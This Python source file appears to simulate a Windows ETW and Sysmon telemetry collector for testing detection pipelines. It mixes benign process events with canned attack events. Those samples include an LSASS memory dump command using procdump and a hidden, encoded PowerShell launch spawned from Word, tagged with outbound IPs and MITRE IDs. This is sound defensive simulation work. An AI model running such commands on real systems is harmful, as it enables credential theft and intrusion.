import random
from typing import Dict, Any, List

class WindowsEtwMonitor:
    """
    Windows ETW & Sysmon telemetry collector simulation.
    Monitors process lineage, registry modifications, and LSASS memory access.
    """
    def __init__(self, simulate_attacks: bool = False):
        self.simulate_attacks = simulate_attacks
        self.benign_processes = [
            {"proc": "svchost.exe", "cmd": "C:\\Windows\\system32\\svchost.exe -k netsvcs"},
            {"proc": "lsass.exe", "cmd": "C:\\Windows\\system32\\lsass.exe"},
            {"proc": "explorer.exe", "cmd": "C:\\Windows\\explorer.exe"},
            {"proc": "msedge.exe", "cmd": "C:\\Program Files\\Microsoft\\Edge\\Application\\msedge.exe"}
        ]
        self.attack_patterns = [
            {
                "event_type": "PROCESS_SPAWN",
                "severity_level": 5,
                "process_name": "procdump.exe",
                "process_id": random.randint(4000, 8000),
                "command_line": "procdump.exe -ma lsass.exe C:\\temp\\lsass.dmp",
                "destination_ip": "198.51.100.22",
                "destination_port": 8888,
                "file_hash": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
                "mitre_tactic": "Credential Access",
                "mitre_technique": "T1003",
                "raw_payload": {"sysmon_event_id": 10, "target_image": "C:\\Windows\\system32\\lsass.exe", "granted_access": "0x1fffff"}
            },
            {
                "event_type": "PROCESS_SPAWN",
                "severity_level": 4,
                "process_name": "powershell.exe",
                "process_id": random.randint(4000, 8000),
                "command_line": "powershell.exe -NoP -NonI -W Hidden -Enc JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0...",
                "destination_ip": "185.220.101.99",
                "destination_port": 443,
                "file_hash": "f4e2d1c0b9a8f7e6d5c4b3a2f1e0d9c8b7a6f5e4",
                "mitre_tactic": "Execution",
                "mitre_technique": "T1059",
                "raw_payload": {"sysmon_event_id": 1, "parent": "winword.exe"}
            }
        ]

    def collect(self) -> List[Dict[str, Any]]:
        events = []
        for _ in range(random.randint(1, 3)):
            bp = random.choice(self.benign_processes)
            events.append({
                "event_type": "PROCESS_SPAWN",
                "severity_level": 1,
                "process_name": bp["proc"],
                "process_id": random.randint(500, 3000),
                "command_line": bp["cmd"],
                "file_hash": "87f8e2d4a9b7c8e6f5a4b3c2d1e0f9a8b7c6d5a1",
                "mitre_tactic": None,
                "mitre_technique": None,
                "raw_payload": {"os": "Windows", "collector": "ETW_Sysmon"}
            })

        if self.simulate_attacks and random.random() < 0.25:
            events.append(random.choice(self.attack_patterns))

        return events
